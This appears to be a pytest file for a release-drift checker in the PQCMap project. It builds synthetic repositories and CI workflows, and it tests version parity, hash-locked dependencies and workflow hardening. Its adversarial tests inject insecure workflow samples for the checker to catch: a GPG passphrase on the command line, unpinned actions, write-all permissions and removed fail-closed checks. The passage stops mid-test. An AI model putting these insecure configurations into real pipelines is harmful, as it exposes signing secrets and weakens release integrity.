"""4-pillar unit & adversarial tests for scripts/check_release_drift.py."""

from __future__ import annotations

import importlib.util
import pathlib
import textwrap

import pytest
import yaml

from pqcmap_cbom import __version__ as CURRENT_VERSION

_SCRIPT_PATH = (
    pathlib.Path(__file__).resolve().parents[2] / "scripts" / "check_release_drift.py"
)
_SPEC = importlib.util.spec_from_file_location("check_release_drift", _SCRIPT_PATH)
if _SPEC is None or _SPEC.loader is None:
    raise RuntimeError(f"Unable to load {_SCRIPT_PATH}")
_drift_mod = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(_drift_mod)

SYNTH_VERSION = "1.2.3"
CANONICAL_ORG_REPO = "github.com/NullEgress/PQCMap"
LEGACY_ORG_SLUG = "github.com/" + "shade/pqcmap"


def _make_valid_repo(tmp_path: pathlib.Path) -> pathlib.Path:
    """Create a minimal synthetic repository structure passing all zero-drift checks."""
    repo = tmp_path / "synth_repo"
    repo.mkdir(parents=True)

    (repo / "cmd" / "pqcmap").mkdir(parents=True)
    (repo / "internal" / "nistpolicy").mkdir(parents=True)
    (repo / "analyzer" / "src" / "pqcmap_cbom" / "policies").mkdir(parents=True)
    (repo / "analyzer" / "tests").mkdir(parents=True)
    (repo / "scripts").mkdir(parents=True)
    (repo / "packaging").mkdir()
    (repo / ".github" / "workflows").mkdir(parents=True)

    (repo / "Makefile").write_text(f"VERSION ?= {SYNTH_VERSION}\n", encoding="utf-8")
    (repo / "go.mod").write_text(f"module {CANONICAL_ORG_REPO}\n", encoding="utf-8")
    (repo / "LICENSE").write_text("Apache-2.0\n", encoding="utf-8")
    (repo / "analyzer" / "LICENSE").write_text("Apache-2.0\n", encoding="utf-8")
    (repo / "README.md").write_text("# PQCMap\n", encoding="utf-8")
    (repo / "analyzer" / "README.md").write_text("# pqcmap-cbom\n", encoding="utf-8")
    (repo / "scripts" / "verify_python_dist.py").write_text("# stub\n", encoding="utf-8")
    (repo / "scripts" / "render_homebrew_formula.py").write_text("# stub\n", encoding="utf-8")
    synth_policy = '{"schema_version":"pqcmap.nist-policy.v1"}\n'
    (repo / "packaging" / "nist-transition-policy.json").write_text(
        synth_policy, encoding="utf-8"
    )
    (repo / "internal" / "nistpolicy" / "nist-transition-policy.json").write_text(
        synth_policy, encoding="utf-8"
    )
    (
        repo
        / "analyzer"
        / "src"
        / "pqcmap_cbom"
        / "policies"
        / "nist-transition-policy.json"
    ).write_text(synth_policy, encoding="utf-8")
    (repo / "cmd" / "pqcmap" / "main.go").write_text(
        f'package main\nvar version = "{SYNTH_VERSION}"\n',
        encoding="utf-8",
    )
    (repo / "analyzer" / "pyproject.toml").write_text(
        textwrap.dedent(
            f"""\
            [build-system]
            requires = ["shared-pkg>=1.0.0"]
            build-backend = "setuptools.build_meta"

            [project]
            name = "pqcmap-cbom"
            version = "{SYNTH_VERSION}"
            readme = "README.md"
            license = "Apache-2.0"
            license-files = ["LICENSE"]
            dependencies = ["shared-pkg>=1.0.0"]

            [project.optional-dependencies]
            ast = ["shared-pkg>=1.0.0"]
            dev = ["shared-pkg>=1.0.0"]

            [project.urls]
            Homepage = "https://github.com/NullEgress/PQCMap"
            Documentation = "https://nullegress.github.io/PQCMap/"
            Repository = "https://github.com/NullEgress/PQCMap"
            Issues = "https://github.com/NullEgress/PQCMap/issues"
            Changelog = "https://github.com/NullEgress/PQCMap/blob/main/CHANGELOG.md"

            [tool.setuptools.package-data]
            pqcmap_cbom = ["schemas/*.json", "templates/*.j2", "policies/*.json"]
            """
        ),
        encoding="utf-8",
    )
    (repo / "analyzer" / "src" / "pqcmap_cbom" / "__init__.py").write_text(
        f'__version__ = "{SYNTH_VERSION}"\n',
        encoding="utf-8",
    )
    (repo / "CHANGELOG.md").write_text(
        "## [Unreleased]\n\n"
        f"## [{SYNTH_VERSION}] - 2026-12-26\n\n"
        f"[Unreleased]: https://{CANONICAL_ORG_REPO}/compare/v{SYNTH_VERSION}...HEAD\n"
        f"[{SYNTH_VERSION}]: https://{CANONICAL_ORG_REPO}/compare/v1.2.2...v{SYNTH_VERSION}\n",
        encoding="utf-8",
    )

    for name in (
        "requirements-ast.txt",
        "requirements-build.txt",
        "requirements-ci.txt",
        "requirements-runtime.txt",
    ):
        (repo / "packaging" / name).write_text(
            f"shared-pkg==1.0.0 --hash=sha256:{'a' * 64}\n",
            encoding="utf-8",
        )

    (repo / ".github" / "workflows" / "release.yml").write_text(
        textwrap.dedent(
            """\
            name: Release
            on:
              push:
                tags:
                  - "v*"
              workflow_dispatch: {}
            permissions: {}
            jobs:
              validation-gate:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Validate ref
                    env:
                      REF_TYPE: ${{ github.ref_type }}
                    run: |
                      if [ "$REF_TYPE" != "tag" ]; then exit 1; fi
                  - name: Checkout
                    uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
                    with:
                      ref: ${{ github.sha }}
                      persist-credentials: false
              test-go:
                runs-on: ${{ matrix.os }}
                timeout-minutes: 20
                permissions:
                  contents: read
                strategy:
                  matrix:
                    os: [ubuntu-latest, windows-latest]
                steps:
                  - name: Run Go tests
                    shell: bash
                    env:
                      RUNNER_OS_NAME: ${{ runner.os }}
                    run: |
                      if [ "$RUNNER_OS_NAME" = "Windows" ]; then
                        go test -count=1 -p 4 -timeout 10m ./...
                      else
                        go test -count=1 -race -p 4 -timeout 10m ./...
                      fi
              test-python:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Install deps
                    run: |
                      .venv/bin/pip install --no-cache-dir --require-hashes \
                        --only-binary=:all: -r packaging/requirements-ci.txt
                      .venv/bin/pip install --no-cache-dir --no-deps \
                        --no-build-isolation -e ./analyzer
                  - name: ShellCheck
                    shell: bash
                    run: shellcheck --norc -s bash scripts/*.sh docs/demo/*.sh
              build-and-sbom:
                runs-on: ubuntu-latest
                timeout-minutes: 30
                permissions:
                  contents: read
                steps:
                  - name: Build dists
                    run: |
                      chmod 0755 "$stage/pqcmap"
                      chmod 0644 "$stage/LICENSE" "$stage/README.md"
                      tar --owner=0 --group=0 --numeric-owner -C "$stage" -czf \\
                        "release-assets/pqcmap-${VERSION}-linux-amd64.tar.gz" \\
                        pqcmap LICENSE README.md
                      (cd "$stage" && zip -q -r -X \\
                        "$GITHUB_WORKSPACE/release-assets/pqcmap-${VERSION}-windows-amd64.zip" \\
                        pqcmap.exe LICENSE README.md)
                      .venv-build/bin/python -m build --no-isolation \
                        --outdir release-assets analyzer
                  - name: Generate CycloneDX SBOM
                    uses: anchore/sbom-action@dfcb83b97731532d72be422cbc51ee64adb6fd56
                    with:
                      path: .
                      format: cyclonedx-json
                      output-file: release-assets/pqcmap-v1.2.3.cdx.json
                  - name: Generate SPDX SBOM
                    uses: anchore/sbom-action@dfcb83b97731532d72be422cbc51ee64adb6fd56
                    with:
                      path: .
                      format: spdx-json
                      output-file: release-assets/pqcmap-v1.2.3.spdx.json
                  - name: Verify non-empty SBOMs
                    shell: bash
                    run: |
                      python3 - <<'PY'
                      import json, pathlib
                      cdx_p = pathlib.Path("release-assets/pqcmap-v1.2.3.cdx.json")
                      spdx_p = pathlib.Path("release-assets/pqcmap-v1.2.3.spdx.json")
                      cdx = json.loads(cdx_p.read_text(encoding="utf-8"))
                      spdx = json.loads(spdx_p.read_text(encoding="utf-8"))
                      if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):
                          raise SystemExit("invalid CycloneDX SBOM")
                      if not spdx.get("spdxVersion") or not spdx.get("packages"):
                          raise SystemExit("invalid SPDX SBOM")
                      PY
                  - name: Sign
                    env:
                      IS_PRERELEASE: "false"
                      GPG_KEY: ${{ secrets.RELEASE_GPG_PRIVATE_KEY }}
                      GPG_PASSPHRASE: ${{ secrets.RELEASE_GPG_PASSPHRASE }}
                    run: |
                      (cd release-assets && LC_ALL=C sha256sum pqcmap-* > SHA256SUMS)
                      if [ "$IS_PRERELEASE" != "true" ]; then
                        if [ -z "$GPG_KEY" ]; then exit 1; fi
                        printf '%s\\n' "$GPG_PASSPHRASE" | gpg --batch \\
                          --pinentry-mode loopback --passphrase-fd 0 \\
                          --import <(printf '%s' "$GPG_KEY")
                        printf '%s\\n' "$GPG_PASSPHRASE" | gpg --batch --yes \\
                          --pinentry-mode loopback --passphrase-fd 0 --armor \\
                          --detach-sign --output release-assets/SHA256SUMS.asc \\
                          release-assets/SHA256SUMS
                        gpg --verify release-assets/SHA256SUMS.asc \\
                          release-assets/SHA256SUMS
                      else
                        printf '%s\\n' "$EPHEM_PASS" | gpg --batch \\
                          --pinentry-mode loopback --passphrase-fd 0 \\
                          --quick-generate-key "Ephemeral <e@example.invalid>" ed25519 sign 1d
                      fi
              smoke-test-artifacts:
                runs-on: ${{ matrix.os }}
                timeout-minutes: 20
                permissions:
                  contents: read
                strategy:
                  matrix:
                    include:
                      - os: ubuntu-latest
                      - os: windows-latest
                steps:
                  - name: Setup Python
                    id: setup-python
                    uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0
                    with:
                      python-version: "3.12"
                  - name: Smoke verify
                    shell: bash
                    env:
                      PY_BIN: ${{ steps.setup-python.outputs.python-path }}
                    run: |
                      "$PY_BIN" --version
                      "./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "
                      ./extracted/pqcmap help >/dev/null
              attest-and-publish:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: write
                steps:
                  - name: Check ASC
                    run: |
                      if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi
                  - name: Attest
                    uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8
                    with:
                      subject-path: |
                        release-assets/*.whl
                        release-assets/SHA256SUMS
              publish-testpypi:
                if: >-
                  startsWith(github.ref, 'refs/tags/v') &&
                  needs.validation-gate.outputs.is_prerelease == 'true'
                needs: [validation-gate, build-and-sbom, smoke-test-artifacts]
                runs-on: ubuntu-latest
                environment: testpypi
                timeout-minutes: 15
                permissions:
                  id-token: write
                steps:
                  - name: Publish TestPyPI
                    uses: pypa/gh-action-pypi-publish@7245906fb61fa33a13554f9d5fb856fe61758086
                    with:
                      packages-dir: pydist/
                      repository-url: https://test.pypi.org/legacy/
              publish-pypi:
                if: >-
                  startsWith(github.ref, 'refs/tags/v') &&
                  needs.validation-gate.outputs.is_prerelease != 'true'
                needs: [validation-gate, build-and-sbom, smoke-test-artifacts, attest-and-publish]
                runs-on: ubuntu-latest
                environment: Prod
                timeout-minutes: 15
                permissions:
                  id-token: write
                steps:
                  - name: Publish PyPI
                    uses: pypa/gh-action-pypi-publish@7245906fb61fa33a13554f9d5fb856fe61758086
                    with:
                      packages-dir: pydist/
              publish-homebrew-tap:
                if: >-
                  startsWith(github.ref, 'refs/tags/v') &&
                  needs.validation-gate.outputs.is_prerelease != 'true'
                needs: [validation-gate, build-and-sbom, smoke-test-artifacts, attest-and-publish]
                runs-on: ubuntu-latest
                environment: homebrew-tap
                timeout-minutes: 15
                permissions: {}
                steps:
                  - name: Checkout tap
                    uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
                    with:
                      repository: NullEgress/homebrew-tap-pqcmap
                      ref: main
                      persist-credentials: false
            """
        ),
        encoding="utf-8",
    )

    (repo / ".github" / "workflows" / "release-rehearsal.yml").write_text(
        textwrap.dedent(
            """\
            name: Rehearsal
            on:
              pull_request:
                paths:
                  - ".github/workflows/**"
                  - "packaging/**"
                  - "scripts/**"
                  - "Makefile"
                  - "go.mod"
                  - "go.sum"
                  - "analyzer/pyproject.toml"
                  - "analyzer/src/pqcmap_cbom/**"
                  - "analyzer/tests/**"
                  - "lab/**"
                  - "lab/simulators/**"
                  - "lab/configs/**"
                  - "docs/**"
                  - "assets/**"
                  - "site/**"
                  - "CHANGELOG.md"
                  - "README.md"
                  - "SECURITY.md"
                  - "LICENSE"
                  - "cmd/**"
                  - "internal/**"
            permissions: {}
            jobs:
              test-go:
                runs-on: ${{ matrix.os }}
                timeout-minutes: 20
                permissions:
                  contents: read
                strategy:
                  matrix:
                    os: [ubuntu-latest, windows-latest]
                steps:
                  - name: Run Go tests
                    shell: bash
                    env:
                      RUNNER_OS_NAME: ${{ runner.os }}
                    run: |
                      if [ "$RUNNER_OS_NAME" = "Windows" ]; then
                        go test -count=1 -p 4 -timeout 10m ./...
                      else
                        go test -count=1 -race -p 4 -timeout 10m ./...
                      fi
              docs-site-smoke:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Setup Node.js
                    uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce
                    with:
                      node-version: "24"
                  - name: Build docs
                    shell: bash
                    run: |
                      cd site && npm ci --no-fund --no-audit && npm run build && npm run verify:dist
              build-bundle-sbom-and-sign-dryrun:
                needs: [test-go, docs-site-smoke]
                runs-on: ubuntu-latest
                timeout-minutes: 30
                permissions:
                  contents: read
                steps:
                  - name: Build bundle
                    shell: bash
                    run: |
                      chmod 0755 "$stage/pqcmap"
                      chmod 0644 "$stage/LICENSE" "$stage/README.md"
                      tar --owner=0 --group=0 --numeric-owner -C "$stage" -czf \\
                        "release-bundle/pqcmap-${VERSION}-linux-amd64.tar.gz" \\
                        pqcmap LICENSE README.md
                      (cd "$stage" && zip -q -r -X \\
                        "$GITHUB_WORKSPACE/release-bundle/pqcmap-${VERSION}-windows-amd64.zip" \\
                        pqcmap.exe LICENSE README.md)
                  - name: Generate CycloneDX SBOM
                    uses: anchore/sbom-action@dfcb83b97731532d72be422cbc51ee64adb6fd56
                    with:
                      path: .
                      format: cyclonedx-json
                      output-file: release-bundle/pqcmap-v1.2.3.cdx.json
                  - name: Generate SPDX SBOM
                    uses: anchore/sbom-action@dfcb83b97731532d72be422cbc51ee64adb6fd56
                    with:
                      path: .
                      format: spdx-json
                      output-file: release-bundle/pqcmap-v1.2.3.spdx.json
                  - name: Verify non-empty SBOMs
                    shell: bash
                    run: |
                      python3 - <<'PY'
                      import json, pathlib
                      cdx_p = pathlib.Path("release-bundle/pqcmap-v1.2.3.cdx.json")
                      spdx_p = pathlib.Path("release-bundle/pqcmap-v1.2.3.spdx.json")
                      cdx = json.loads(cdx_p.read_text(encoding="utf-8"))
                      spdx = json.loads(spdx_p.read_text(encoding="utf-8"))
                      if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):
                          raise SystemExit("invalid CycloneDX SBOM")
                      if not spdx.get("spdxVersion") or not spdx.get("packages"):
                          raise SystemExit("invalid SPDX SBOM")
                      PY
                  - name: Sign dry-run
                    shell: bash
                    run: |
                      (cd release-bundle && LC_ALL=C sha256sum pqcmap-* > SHA256SUMS)
                      printf '%s\\n' "$EPHEM_PASS" | gpg --batch \\
                        --pinentry-mode loopback --passphrase-fd 0 \\
                        --import <(printf '%s' "$EXPORTED_KEY")
                      printf '%s\\n' "$EPHEM_PASS" | gpg --batch --yes \\
                        --pinentry-mode loopback --passphrase-fd 0 --armor \\
                        --detach-sign --output release-bundle/SHA256SUMS.asc \\
                        release-bundle/SHA256SUMS
                      gpg --verify release-bundle/SHA256SUMS.asc release-bundle/SHA256SUMS
              smoke-test-artifacts:
                runs-on: ${{ matrix.os }}
                timeout-minutes: 20
                permissions:
                  contents: read
                strategy:
                  matrix:
                    include:
                      - os: ubuntu-latest
                      - os: windows-latest
                steps:
                  - name: Setup Python
                    id: setup-python
                    uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0
                    with:
                      python-version: "3.12"
                  - name: Smoke verify
                    shell: bash
                    env:
                      PY_BIN: ${{ steps.setup-python.outputs.python-path }}
                    run: |
                      "$PY_BIN" --version
                      "./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "
              test:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Checkout
                    uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
                    with:
                      persist-credentials: false
                  - name: ShellCheck
                    shell: bash
                    run: shellcheck --norc -s bash scripts/*.sh docs/demo/*.sh
            """
        ),
        encoding="utf-8",
    )

    (repo / ".github" / "workflows" / "ci.yml").write_text(
        textwrap.dedent(
            """\
            name: CI
            on:
              push:
                branches: [main]
            permissions: {}
            jobs:
              go-test-matrix:
                runs-on: ${{ matrix.os }}
                timeout-minutes: 20
                permissions:
                  contents: read
                strategy:
                  matrix:
                    os: [ubuntu-latest, windows-latest]
                steps:
                  - name: Run Go tests
                    shell: bash
                    env:
                      RUNNER_OS_NAME: ${{ runner.os }}
                    run: |
                      if [ "$RUNNER_OS_NAME" = "Windows" ]; then
                        go test -count=1 -p 4 -timeout 10m ./...
                      else
                        go test -count=1 -race -p 4 -timeout 10m ./...
                      fi
              docs-site-smoke:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Setup Node.js
                    uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce
                    with:
                      node-version: "24"
                  - name: Build docs
                    shell: bash
                    run: |
                      cd site && npm ci --no-fund --no-audit && npm run build && npm run verify:dist
              build-and-sbom-smoke:
                needs: [go-test-matrix, docs-site-smoke]
                runs-on: ubuntu-latest
                timeout-minutes: 25
                permissions:
                  contents: read
                steps:
                  - name: Generate CycloneDX SBOM
                    uses: anchore/sbom-action@dfcb83b97731532d72be422cbc51ee64adb6fd56
                    with:
                      path: .
                      format: cyclonedx-json
                      output-file: dist/pqcmap-ci.cdx.json
                  - name: Generate SPDX SBOM
                    uses: anchore/sbom-action@dfcb83b97731532d72be422cbc51ee64adb6fd56
                    with:
                      path: .
                      format: spdx-json
                      output-file: dist/pqcmap-ci.spdx.json
                  - name: Verify non-empty SBOMs
                    shell: bash
                    run: |
                      python3 - <<'PY'
                      import json, pathlib
                      cdx_p = pathlib.Path("dist/pqcmap-ci.cdx.json")
                      spdx_p = pathlib.Path("dist/pqcmap-ci.spdx.json")
                      cdx = json.loads(cdx_p.read_text(encoding="utf-8"))
                      spdx = json.loads(spdx_p.read_text(encoding="utf-8"))
                      if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):
                          raise SystemExit("invalid CycloneDX SBOM")
                      if not spdx.get("spdxVersion") or not spdx.get("packages"):
                          raise SystemExit("invalid SPDX SBOM")
                      PY
              test:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Checkout
                    uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
                    with:
                      persist-credentials: false
                  - name: ShellCheck
                    shell: bash
                    run: shellcheck --norc -s bash scripts/*.sh docs/demo/*.sh
            """
        ),
        encoding="utf-8",
    )

    return repo


class TestPillar1ErgonomicsAndCLI:
    """Pillar 1: Ergonomics, live repository parity & CLI behavior."""

    def test_live_repo_version_workflows_and_lockfiles_pass(self) -> None:
        """Live repository version parity, workflows, and lockfiles pass cleanly."""
        ver_errors, canonical = _drift_mod.check_version_parity(f"v{CURRENT_VERSION}")
        assert ver_errors == []
        assert canonical == CURRENT_VERSION
        rc_errors, _ = _drift_mod.check_version_parity(f"v{CURRENT_VERSION}-rc1")
        assert rc_errors == []
        assert _drift_mod.check_workflows() == []
        assert _drift_mod.check_lockfiles() == []

    def test_minimal_synthetic_repo_passes(self, tmp_path: pathlib.Path) -> None:
        """Minimal synthetic repo passes run_all_checks(repo_root=repo) == []."""
        repo = _make_valid_repo(tmp_path)
        assert _drift_mod.run_all_checks(repo_root=repo) == []

    def test_main_returns_zero_on_valid_repo_and_tags(
        self,
        tmp_path: pathlib.Path,
        capsys: pytest.CaptureFixture[str],
    ) -> None:
        """main() succeeds with no tag, exact stable tag, and -rc1 tag."""
        repo = _make_valid_repo(tmp_path)
        assert _drift_mod.main(["--repo-root", str(repo)]) == 0
        assert (
            _drift_mod.main(["--repo-root", str(repo), "--tag", f"v{SYNTH_VERSION}"]) == 0
        )
        assert (
            _drift_mod.main(
                ["--repo-root", str(repo), "--tag", f"v{SYNTH_VERSION}-rc1"]
            )
            == 0
        )
        assert "RELEASE_DRIFT_CHECK_PASS" in capsys.readouterr().out

    def test_main_returns_one_on_mismatched_or_malformed_tag(
        self,
        tmp_path: pathlib.Path,
        capsys: pytest.CaptureFixture[str],
    ) -> None:
        """Mismatched or malformed tags return exit code 1 with DRIFT_ERROR on stderr."""
        repo = _make_valid_repo(tmp_path)
        assert _drift_mod.main(["--repo-root", str(repo), "--tag", "v9.9.9"]) == 1
        assert "DRIFT_ERROR:" in capsys.readouterr().err
        assert _drift_mod.main(["--repo-root", str(repo), "--tag", "bad"]) == 1
        assert "DRIFT_ERROR:" in capsys.readouterr().err


class TestPillar2OperationalAndSEC09:
    """Pillar 2: Operational & SEC-09 lockfile/build-isolation edge cases."""

    def test_lockfile_version_split_rejection(self, tmp_path: pathlib.Path) -> None:
        """Cross-lockfile version split is rejected."""
        repo = _make_valid_repo(tmp_path)
        (repo / "packaging" / "requirements-runtime.txt").write_text(
            f"shared-pkg==2.0.0 --hash=sha256:{'a' * 64}\n",
            encoding="utf-8",
        )
        errors = _drift_mod.check_lockfiles(repo_root=repo)
        assert any("version split" in e for e in errors)

    def test_lockfile_hash_set_mismatch_rejection(self, tmp_path: pathlib.Path) -> None:
        """Cross-lockfile hash-set mismatch for shared package is rejected."""
        repo = _make_valid_repo(tmp_path)
        (repo / "packaging" / "requirements-runtime.txt").write_text(
            f"shared-pkg==1.0.0 --hash=sha256:{'b' * 64}\n",
            encoding="utf-8",
        )
        errors = _drift_mod.check_lockfiles(repo_root=repo)
        assert any("hash-set mismatch" in e for e in errors)

    def test_unpinned_or_missing_lockfile_rejection(self, tmp_path: pathlib.Path) -> None:
        """Unpinned lockfile entries and missing required lockfiles are rejected."""
        repo = _make_valid_repo(tmp_path)
        (repo / "packaging" / "requirements-ast.txt").write_text(
            "shared-pkg>=1.0.0\n",
            encoding="utf-8",
        )
        errors = _drift_mod.check_lockfiles(repo_root=repo)
        assert any("invalid lockfile entry" in e for e in errors)

        (repo / "packaging" / "requirements-ast.txt").unlink()
        missing_errors = _drift_mod.check_lockfiles(repo_root=repo)
        assert any("missing required hash-locked requirements file" in e for e in missing_errors)

    def test_workflow_build_missing_no_isolation(self, tmp_path: pathlib.Path) -> None:
        """Workflow python -m build without --no-isolation is rejected."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        release_wf.write_text(
            release_wf.read_text(encoding="utf-8").replace(
                "python -m build --no-isolation",
                "python -m build",
            ),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("--no-isolation" in e for e in errors)

    def test_workflow_pip_install_missing_hashes(self, tmp_path: pathlib.Path) -> None:
        """Workflow pip install without --require-hashes / --only-binary=:all: is rejected."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        release_wf.write_text(
            release_wf.read_text(encoding="utf-8").replace("--require-hashes", ""),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("--require-hashes" in e for e in errors)

    def test_workflow_pip_install_editable_extras_rejection(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """Workflow editable pip install with extras or without --no-build-isolation fails."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        release_wf.write_text(
            release_wf.read_text(encoding="utf-8").replace(
                "--no-build-isolation -e ./analyzer",
                "--no-build-isolation -e './analyzer[ast,dev]'",
            ),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("editable pip install target" in e for e in errors)


class TestPillar3Boundaries:
    """Pillar 3: Cross-component YAML, changelog, and anti-relaxation boundaries."""

    def test_load_strict_yaml_rejects_anchor_alias_and_duplicate_keys(self) -> None:
        """load_strict_yaml rejects YAML anchors, aliases, and duplicate mapping keys."""
        with pytest.raises(yaml.composer.ComposerError, match="anchor"):
            _drift_mod.load_strict_yaml("key: &a value\n")
        with pytest.raises(yaml.composer.ComposerError, match="alias"):
            _drift_mod.load_strict_yaml("first: 1\nsecond: *a\n")
        with pytest.raises(yaml.constructor.ConstructorError, match="duplicate"):
            _drift_mod.load_strict_yaml("key: value1\nkey: value2\n")

    def test_changelog_bad_ordering_and_non_canonical_urls(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """CHANGELOG.md bad section ordering and non-NullEgress compare URLs fail."""
        repo = _make_valid_repo(tmp_path)
        cl = repo / "CHANGELOG.md"
        cl.write_text(
            f"## [{SYNTH_VERSION}]\n\n## [Unreleased]\n\n"
            f"[Unreleased]: https://{CANONICAL_ORG_REPO}/compare/v{SYNTH_VERSION}...HEAD\n"
            f"[{SYNTH_VERSION}]: https://github.com/other/repo/releases/tag/v{SYNTH_VERSION}\n",
            encoding="utf-8",
        )
        errors, _ = _drift_mod.check_version_parity(None, repo_root=repo)
        assert any("must appear above" in e for e in errors)
        assert any("must use" in e for e in errors)

    def test_rehearsal_workflow_missing_required_paths(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """release-rehearsal.yml missing packaging/** or analyzer/src/pqcmap_cbom/** fails."""
        repo = _make_valid_repo(tmp_path)
        reh = repo / ".github" / "workflows" / "release-rehearsal.yml"
        orig_reh = reh.read_text(encoding="utf-8")
        mut_reh = orig_reh.replace('      - "packaging/**"\n', "")
        assert mut_reh != orig_reh
        reh.write_text(mut_reh, encoding="utf-8")
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("on.pull_request.paths must include 'packaging/**'" in e for e in errors)

    def test_prohibited_assert_and_suppression_detection(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """assert in scripts/ or analyzer/src/ and suppression tokens are rejected."""
        repo = _make_valid_repo(tmp_path)
        (repo / "scripts" / "helper.py").write_text("assert True\n", encoding="utf-8")
        noqa_tok = "#" + " noqa: F401"
        (repo / "analyzer" / "src" / "pqcmap_cbom" / "bad.py").write_text(
            f"x = 1  {noqa_tok}\n",
            encoding="utf-8",
        )
        syntax_errors = _drift_mod.check_python_syntax_and_no_src_asserts(repo_root=repo)
        supp_errors = _drift_mod.check_suppressions_and_links(repo_root=repo)
        assert any("prohibited assert" in e for e in syntax_errors)
        assert any("prohibited suppression token" in e for e in supp_errors)


class TestPillar4AdversarialSEC08SEC09SEC10:
    """Pillar 4: Adversarial security gate tests (SEC-08, SEC-09, SEC-10)."""

    def test_comment_spoofed_persist_credentials_rejected(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """Comment-spoofed '# persist-credentials: false' cannot bypass YAML-AST check."""
        repo = _make_valid_repo(tmp_path)
        ci_wf = repo / ".github" / "workflows" / "ci.yml"
        ci_wf.write_text(
            ci_wf.read_text(encoding="utf-8").replace(
                "persist-credentials: false",
                "# persist-credentials: false",
            ),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("persist-credentials" in e for e in errors)

    def test_gpg_passphrase_argv_and_file_rejected(self, tmp_path: pathlib.Path) -> None:
        """gpg --passphrase '$SECRET' and --passphrase-file are rejected."""
        repo = _make_valid_repo(tmp_path)
        ci_wf = repo / ".github" / "workflows" / "ci.yml"
        ci_wf.write_text(
            ci_wf.read_text(encoding="utf-8")
            + textwrap.indent(
                textwrap.dedent(
                    """\
                    - name: Leak passphrase
                      run: |
                        gpg --batch --passphrase "$SECRET" --detach-sign a.txt
                        gpg --batch --passphrase-file /tmp/pw --detach-sign a.txt
                    """
                ),
                "      ",
            ),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert sum("prohibited gpg" in e for e in errors) == 2

    def test_unpinned_action_and_write_all_rejected(self, tmp_path: pathlib.Path) -> None:
        """Unpinned uses: actions/checkout@v7 and permissions: write-all fail closed."""
        repo = _make_valid_repo(tmp_path)
        ci_wf = repo / ".github" / "workflows" / "ci.yml"
        ci_wf.write_text(
            ci_wf.read_text(encoding="utf-8")
            .replace(
                "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
                "actions/checkout@v7",
            )
            .replace("permissions: {}", "permissions: write-all"),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("unpinned action" in e for e in errors)
        assert any("write-all" in e for e in errors)

    def test_release_checkout_ref_refcheck_order_and_dispatch_inputs(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """release.yml enforces ref: github.sha, pre-checkout ref_type check, and empty dispatch."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        original = release_wf.read_text(encoding="utf-8")

        release_wf.write_text(
            original.replace("ref: ${{ github.sha }}", "ref: main")
            .replace(
                "workflow_dispatch: {}",
                "workflow_dispatch:\n    inputs:\n      tag:\n        type: string",
            )
            .replace('if [ "$REF_TYPE" != "tag" ]; then exit 1; fi', "echo noop"),
            encoding="utf-8",
        )
        errors = _drift_mod.check_workflows(repo_root=repo)
        assert any("with.ref" in e for e in errors)
        assert any("workflow_dispatch" in e for e in errors)
        assert any("github.ref_type" in e for e in errors)

    def test_release_missing_fail_closed_gpg_asc_or_slsa_subject(
        self,
        tmp_path: pathlib.Path,
    ) -> None:
        """release.yml rejects missing GPG fail-closed check, ASC check, or SHA256SUMS subject."""
        repo = _make_valid_repo(tmp_path)
        release_wf = repo / ".github" / "workflows" / "release.yml"
        release_wf.write_text(
            release_wf.read_text(encoding="utf-8")
            .replace('if [ -z "$GPG_KEY" ]; then exit 1; fi', "echo skip")
            .replace(
                "if [ ! -s release-assets/SHA256SUMS.asc ]; then exit 1; fi",
                "echo skip",
            )
            .replace(
